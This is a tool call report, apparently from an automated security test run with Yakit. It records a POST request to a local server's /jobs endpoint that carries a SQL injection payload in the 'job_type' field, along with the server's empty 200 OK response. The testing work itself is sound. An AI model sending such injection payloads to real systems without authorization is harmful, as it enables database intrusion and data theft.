# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EQgyZjbE5LZZ9apZe8fPfG62Ha

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"job_type": "\" OR \"1\"=\"1\" ORDER BY 1 -- \""}'
content-type: application/json
https: auto
method: POST
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8000/jobs
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8000/jobs)
[info] request packet (276 bytes):
POST /jobs HTTP/1.1
Host: 127.0.0.1:8000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 50

{"job_type": "\" OR \"1\"=\"1\" ORDER BY 1 -- \""}
[info] remote 127.0.0.1:8000 is open
[info] dns: 156ns, connect: 227.105µs, server: 1.337606ms, total: 2.344088ms
[info] response: HTTP/1.1 200 OK (body size: 2)
[info] request packet [size:276] saved to /home/djx/yakit-projects/temp/http-request-24846830.txt
[info] response packet [size:126] saved to /home/djx/yakit-projects/temp/http-response-1261605477.txt
[info] response packet (126 bytes):
HTTP/1.1 200 OK
date: Sat, 30 May 2026 04:47:42 GMT
server: uvicorn
content-type: application/json
Content-Length: 2

[]
``````````

## STDERR

(empty)
